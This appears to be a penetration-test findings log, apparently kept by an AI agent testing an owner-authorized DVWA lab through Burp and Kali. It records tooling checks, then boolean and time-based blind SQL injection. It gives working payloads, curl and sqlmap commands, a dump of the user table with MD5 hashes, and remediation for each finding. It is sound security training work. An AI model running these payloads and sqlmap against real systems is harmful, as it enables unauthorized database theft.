# DVWA — Findings Log

Target: [REDACTED_LOCAL_DVWA_URL] (XAMPP on Windows host, [REDACTED_INTERNAL_IP] from Kali)
Authorization: owner lab environment (DVWA training workflow)

## F-001 — Burp MCP connectivity to DVWA verified (tooling test)
- Phase: recon
- Status: confirmed
- Severity: info
- Target/endpoint: [REDACTED_LOCAL_DVWA_URL], /dvwa/login.php via mcp__burp__send_http1_request
- Timestamp: 2026-08-16T14:38:11Z
- Description: First live test of the Burp Suite MCP path (rule 3b) against the
  DVWA lab. Requests issued from the Windows host through the Burp extension's
  MCP server (127.0.0.1:9876, SSE transport). Application responded correctly:
  /dvwa/ redirects to login.php; login page renders with per-session CSRF
  user_token. Stack fingerprinted from headers: Apache/2.4.58 (Win64),
  OpenSSL/3.1.3, PHP/8.2.12 (XAMPP). DVWA security level cookie defaults to
  `security=impossible`; PHPSESSID is HttpOnly + SameSite=Strict.
- Evidence:
  - Command: mcp__burp__send_http1_request(GET /dvwa/, Host: [REDACTED_LOCAL_HOST]:80)
  - Output: HTTP/1.1 302 Found, Location: login.php,
    Set-Cookie: security=impossible; PHPSESSID=<redacted>; HttpOnly; SameSite=Strict
  - Command: mcp__burp__send_http1_request(GET /dvwa/login.php)
  - Output: HTTP/1.1 200 OK, Content-Length: 1342,
    `<title>Login :: Damn Vulnerable Web Application (DVWA)</title>`,
    hidden `user_token` field present in login form.
- Impact: none (tooling validation).
- Remediation: n/a

## F-002 — MCP-issued requests do NOT appear in Burp proxy HTTP history (tooling note)
- Phase: recon
- Status: confirmed
- Severity: info
- Target/endpoint: mcp__burp__get_proxy_http_history after F-001 requests
- Timestamp: 2026-08-16T14:38:30Z
- Description: send_http1_request/send_http2_request issue requests directly
  from the extension via Montoya `api.http().sendRequest()` (verified in
  source: Tools.kt, github.com/PortSwigger/mcp-server) — an out-of-band
  client that bypasses the Proxy listener, so Burp's proxy HTTP history
  stayed empty ("Reached end of items"). The only UI trace is a one-line
  entry per request in Extensions > MCP > Output. Requests that must be
  visible/auditable in the UI should use create_repeater_tab /
  send_to_intruder (which call api.repeater()/api.intruder() and DO create
  UI tabs), or flow through the proxy listener (browser/client configured
  to 127.0.0.1:8080).
- Evidence:
  - Command: mcp__burp__get_proxy_http_history(count=5, offset=0)
  - Output: "Reached end of items"
- Impact: audit-trail gap if MCP-issued requests are assumed to be logged in
  proxy history.
- Remediation: n/a (expected extension behavior)

## F-003 — Burp proxy routing for Kali-side tools verified end-to-end (rule 5)
- Phase: recon
- Status: confirmed
- Severity: info
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/login.php via proxy http://[REDACTED_INTERNAL_IP]:8080
- Timestamp: 2026-08-16T15:11:51Z
- Description: Owner rebound the Burp proxy listener to 0.0.0.0:8080
  (recommended scope was [REDACTED_INTERNAL_IP] — see Impact). The scoped firewall rule
  was never added (netsh required elevation the agent shell lacks), yet
  Kali-to-proxy connectivity works — host firewall already permitted it.
  End-to-end verification: curl from Kali through the proxy returned HTTP 200,
  and the full request+response is recorded in Burp's proxy history.
- Evidence:
  - Command: mcp__kali__execute_command: curl -m 10 -x http://[REDACTED_INTERNAL_IP]:8080
    -o /dev/null -w 'via-proxy HTTP %{http_code}' http://[REDACTED_INTERNAL_IP]/dvwa/login.php
  - Output: via-proxy HTTP 200
  - Command: mcp__burp__get_proxy_http_history(count=3, offset=0)
  - Output: history item with request "GET /dvwa/login.php HTTP/1.1,
    Host: [REDACTED_INTERNAL_IP], User-Agent: curl/8.20.0" and the full 200 response
    (Apache/2.4.58 Win64, PHP/8.2.12, DVWA login page with user_token).
  - Command (host, read-only): netstat -ano | grep 8080
  - Output: TCP 0.0.0.0:8080 LISTENING (PID 16552, Burp)
- Impact: proxy is reachable on ALL host interfaces, not just VMnet — on any
  untrusted network the host joins, the open proxy is exposed. Recommend
  rebinding to [REDACTED_INTERNAL_IP] and adding the scoped rule:
  netsh advfirewall firewall add rule name="Burp Proxy (lab)" dir=in
  action=allow protocol=TCP localport=8080 remoteip=192.168.63.0/24
  (requires an elevated prompt — outside agent shell privileges).
- Remediation: n/a (tooling validation); hardening note above.

## F-004 — Hound MCP unsuitable as engagement web tool (tooling limitation)
- Phase: recon
- Status: confirmed
- Severity: info
- Target/endpoint: [REDACTED_LOCAL_DVWA_URL]login.php via mcp__hound__mcp_smart_fetch
- Timestamp: 2026-08-16T15:20:00Z
- Description: Two hard blockers make hound unusable against engagement
  targets: (1) built-in SSRF guard rejects internal/loopback targets
  outright — `smart_fetch [REDACTED_LOCAL_DVWA_URL]login.php` returns
  "URL targets internal service: localhost"; (2) vendor docs state
  authenticated sessions are out of scope ("Sites requiring login — Hound
  does page interaction, not authenticated sessions") and no tool accepts
  cookies/headers. Hound's role is therefore open-web research only.
  Evidence-screenshot duty falls to browser_exec (rule 3a).
- Evidence:
  - Command: mcp__hound__mcp_smart_fetch(url=[REDACTED_LOCAL_DVWA_URL]login.php)
  - Output: {"error": "URL targets internal service: localhost"}
- Impact: tool-selection constraint; documented so future sessions don't
  retry hound against lab/internal targets.
- Remediation: n/a

## F-005 — Authenticated post-login screenshot captured via browser_exec (rule 3a)
- Phase: recon
- Status: confirmed
- Severity: info
- Target/endpoint: [REDACTED_LOCAL_DVWA_URL]index.php (authenticated session)
- Timestamp: 2026-08-16T15:26:00Z
- Description: Full evidence chain demonstrated: login performed from Kali
  curl THROUGH the Burp proxy (rule 5 — token flow, 302 -> index.php, all
  requests recorded in Burp history), then the authenticated PHPSESSID was
  injected into a host browser via CDP Network.setCookie (httpOnly honored)
  and the post-login page screenshotted headlessly. Page verified
  authenticated before capture (h1 "Welcome to Damn Vulnerable Web
  Application!", Logout link present). Note: the browser_exec GET for the
  screenshot did not transit the Burp proxy (no proxy support configured in
  the harness) — accepted deviation for rule-3a evidence capture.
- Evidence:
  - Command: mcp__kali__execute_command (login via -x http://[REDACTED_INTERNAL_IP]:8080)
  - Output: login POST -> 302 -> /dvwa/index.php; index.php contains
    "Welcome :: Damn Vulnerable Web Application (DVWA)"
  - Command: browser_exec CDP Network.setCookie(PHPSESSID=..., domain=localhost)
    + goto index.php + capture_screenshot
  - Output: SHOT-PATH captured; h1="Welcome to Damn Vulnerable Web
    Application!", Logout present
  - File: evidence/2026-08-16_index-authenticated.png

    ![Authenticated DVWA index after CDP cookie injection](evidence/2026-08-16_index-authenticated.png)
- Impact: proves the repeatable recipe for authenticated visual evidence:
  Kali-proxied login -> CDP cookie injection -> headless screenshot.
- Remediation: n/a

## F-006 — Boolean-based blind SQL injection in sqli_blind `id` parameter (security: low)
- Phase: vuln-analysis
- Status: confirmed
- Severity: high
- Target/endpoint: GET http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/sqli_blind/?id=<payload>&Submit=Submit (DVWA security level: low)
- Timestamp: 2026-08-16T15:58Z
- Description: The `id` GET parameter is concatenated unsanitized into a SQL
  string context (`WHERE user_id = '$id'`). A TRUE boolean condition
  (`1' AND '1'='1`) returns HTTP 200 with "User ID exists in the database."
  while a FALSE condition (`1' AND '1'='2`) returns HTTP 404 with "User ID is
  MISSING from the database." — a clean boolean oracle (status code + body
  string) allowing bit-by-bit exfiltration of arbitrary SQL query results.
  Session precondition: valid PHPSESSID + `security=low` cookie.
- Evidence:
  - Command (Kali, via Burp proxy -x http://[REDACTED_INTERNAL_IP]:8080):
    curl -sS -b dvwa.jar -i "http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/sqli_blind/?id=1%27%20AND%20%271%27%3D%271&Submit=Submit"
  - Output (TRUE): HTTP/1.1 200 OK, Content-Length: 4703,
    body: <pre>User ID exists in the database.</pre>
  - Command: same URL with id=1%27%20AND%20%271%27%3D%272
  - Output (FALSE): HTTP/1.1 404 Not Found, Content-Length: 4709,
    body: <pre>User ID is MISSING from the database.</pre>
  - Baseline id=1: "User ID exists in the database."
  - Verbatim transcript: [evidence/2026-08-16_F-006_http-transcript.txt](evidence/2026-08-16_F-006_http-transcript.txt)
  - Screenshots (rule 6):

    ![Payload entered in the User ID form](evidence/2026-08-16_F-006_payload-form.png)

    ![Rendered TRUE result: "User ID exists in the database."](evidence/2026-08-16_F-006_result-true.png)

    ![Rendered FALSE result: "User ID is MISSING from the database."](evidence/2026-08-16_F-006_result-false.png)
- Reproduction (step-by-step):
  1. Log in to DVWA (admin/password) and set security level to low
     (Security menu -> low -> Submit; cookie `security=low`).
  2. Open [REDACTED_LOCAL_DVWA_URL]vulnerabilities/sqli_blind/ in a browser.
  3. Enter `1` in the User ID field, Submit -> page shows
     "User ID exists in the database." (HTTP 200).
  4. Enter `1' AND '1'='1` , Submit -> same "exists" message (HTTP 200):
     the injected TRUE condition is evaluated by the SQL query.
  5. Enter `1' AND '1'='2` , Submit -> "User ID is MISSING from the
     database." (HTTP 404): the injected FALSE condition removes the row.
     The 200/404 + exists/MISSING pair is the boolean oracle.
  6. Enter `1' AND SLEEP(5)-- -` , Submit -> response delayed ~5s,
     confirming time-based execution.
- Vulnerable code:

  ```php
  if( isset( $_GET[ 'Submit' ] ) ) {
      $id = $_GET[ 'id' ];
      ...
      $query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id';";
      $result = mysqli_query($GLOBALS["___mysqli_ston"],  $query );
      ...
      if ($exists) {
          $html .= '<pre>User ID exists in the database.</pre>';
      } else {
          header( $_SERVER[ 'SERVER_PROTOCOL' ] . ' 404 Not Found' );
          $html .= '<pre>User ID is MISSING from the database.</pre>';
      }
  }
  ```
- Why it is vulnerable: `$_GET['id']` is copied straight into a quoted SQL
  string with no validation or parameter binding, so an attacker can close the
  quote and append arbitrary boolean/time-based SQL. The application then turns
  the query result into a strong oracle by returning both distinct body text and
  a 200/404 status split.
- File/path reference:
  `D:\xampp\htdocs\dvwa\vulnerabilities\sqli_blind\source\low.php` (lines 3-13, 44-52)
- Impact: full read access to the database via ~8 requests/character boolean
  exfiltration (see F-008 for actual data extraction).
- Remediation: use parameterized queries (prepared statements) for the id
  lookup; never concatenate request input into SQL; enforce integer casting
  for numeric IDs; return a uniform generic response instead of a
  distinguishable exists/missing oracle.

## F-007 — Time-based blind SQL injection in sqli_blind `id` parameter (security: low)
- Phase: vuln-analysis
- Status: confirmed
- Severity: high
- Target/endpoint: GET http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/sqli_blind/?id=<payload>&Submit=Submit (DVWA security level: low)
- Timestamp: 2026-08-16T16:00Z
- Description: The same injection point executes stacked SQL functions;
  `1' AND SLEEP(5)-- -` delays the response by ~5 seconds, proving server-side
  SQL execution independent of the boolean oracle (works even if the
  exists/missing distinction were removed).
- Evidence:
  - Command: curl -sS -x http://[REDACTED_INTERNAL_IP]:8080 -b dvwa.jar -o /dev/null -w '%{time_total}' "<base>?id=1%27%20AND%20SLEEP(5)--%20-&Submit=Submit"
  - Output: baseline id=1: 0.041s; SLEEP(5): 5.127s and 5.054s (two runs)
- Vulnerable code:

  ```php
  $id = $_GET[ 'id' ];
  $query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id';";
  $result = mysqli_query($GLOBALS["___mysqli_ston"],  $query );
  ```
- Why it is vulnerable: because the input reaches MySQL as raw SQL inside the
  query string, injected function calls such as `SLEEP(5)` are executed by the
  database engine. The time delay observed in the response is a direct result of
  this unsafe string concatenation.
- File/path reference:
  `D:\xampp\htdocs\dvwa\vulnerabilities\sqli_blind\source\low.php` (lines 4-13)
- Impact: confirms injection robustly; enables time-based exfiltration as a
  fallback channel and proves arbitrary SQL function execution.
- Remediation: as F-006 (parameterized queries); additionally disable
  stacked/multi-statement support and least-privilege the DB account.

## F-008 — Full database exfiltration via the blind SQLi (databases + dvwa.users incl. MD5 password hashes)
- Phase: exploitation
- Status: confirmed
- Severity: critical
- Target/endpoint: GET http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/sqli_blind/?id=<payload>&Submit=Submit (DVWA security level: low)
- Timestamp: 2026-08-16T16:05Z - 16:09Z
- Description: sqlmap (boolean-based blind technique only, --technique=B,
  4 threads, all traffic via the Burp proxy http://[REDACTED_INTERNAL_IP]:8080 per
  rule 5) fully exploited the F-006 injection point and enumerated the DBMS:
  - sqlmap classification: "AND boolean-based blind - WHERE or HAVING clause",
    Payload: id=1' AND 6690=6690 AND 'PVoR'='PVoR
  - current user: [REDACTED_DB_HOST_CONTEXT] (DB runs with ROOT privileges)
  - current database: dvwa
  - databases [6]: dvwa, information_schema, mysql, performance_schema,
    phpmyadmin, test
  - dvwa.users dumped in full: usernames, roles, first/last names, avatars,
    and unsalted MD5 password hashes (5 rows), e.g.
    admin : 5f4dcc3b5aa765d61d8327deb882cf99 (MD5 "password").
  Dump completed in ~4 minutes (~2500 oracle requests).
- Evidence:
  - Command: sqlmap -u "http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/sqli_blind/?id=1&Submit=Submit"
      --cookie="PHPSESSID=<sid>; security=low" --proxy="http://[REDACTED_INTERNAL_IP]:8080"
      --batch --dbms=mysql --technique=B --threads=4 -p id
      --current-user --current-db --dbs        (run 1: enumeration)
      ... -D dvwa -T users --dump              (run 2: exfiltration)
  - Output: see description; full dump preserved in
    [evidence/2026-08-16_F-008_dvwa-users-dump.csv](evidence/2026-08-16_F-008_dvwa-users-dump.csv) (verbatim copy of
    /tmp/sqlmap_out/[REDACTED_INTERNAL_IP]/dump/dvwa/users.csv on Kali)
- Vulnerable code:

  ```php
  $_DVWA[ 'db_user' ]     = getenv('DB_USER') ?: 'root';
  $_DVWA[ 'db_password' ] = getenv('DB_PASSWORD') ?: '';
  ```

  ```php
  $create_tb = "CREATE TABLE users (... password varchar(32) ...)";
  $insert = "INSERT INTO users VALUES
      ('1','admin','admin','admin',MD5('password'), ...),
      ...
      ('5','Bob','Smith','smithy',MD5('password'), ...);";
  ```
- Why it is vulnerable: once the blind SQLi exposes database contents, DVWA's
  own configuration magnifies the blast radius: the app is configured to talk to
  MySQL as `root`, and the user table stores unsalted 32-character MD5 hashes.
  That combination turns a read primitive into full-schema compromise plus fast
  credential recovery.
- File/path reference:
  `D:\xampp\htdocs\dvwa\config\config.inc.php` (lines 15-21); `D:\xampp\htdocs\dvwa\dvwa\includes\DBMS\MySQL.php` (lines 42-59)
- Impact: complete confidentiality loss for all databases on the server
  ([REDACTED_DB_HOST_CONTEXT] implies read access to every schema, and FILE privilege
  could extend to host file read/write via INTO OUTFILE). Unsalted MD5
  hashes are trivially crackable (admin hash = "password"), enabling
  credential reuse and account takeover.
- Remediation: fix the injection (F-006); run the webapp DB connection as a
  least-privilege account (never root); store passwords with a slow salted
  KDF (bcrypt/Argon2) instead of unsalted MD5; remove unused databases
  (test) and restrict information_schema exposure.
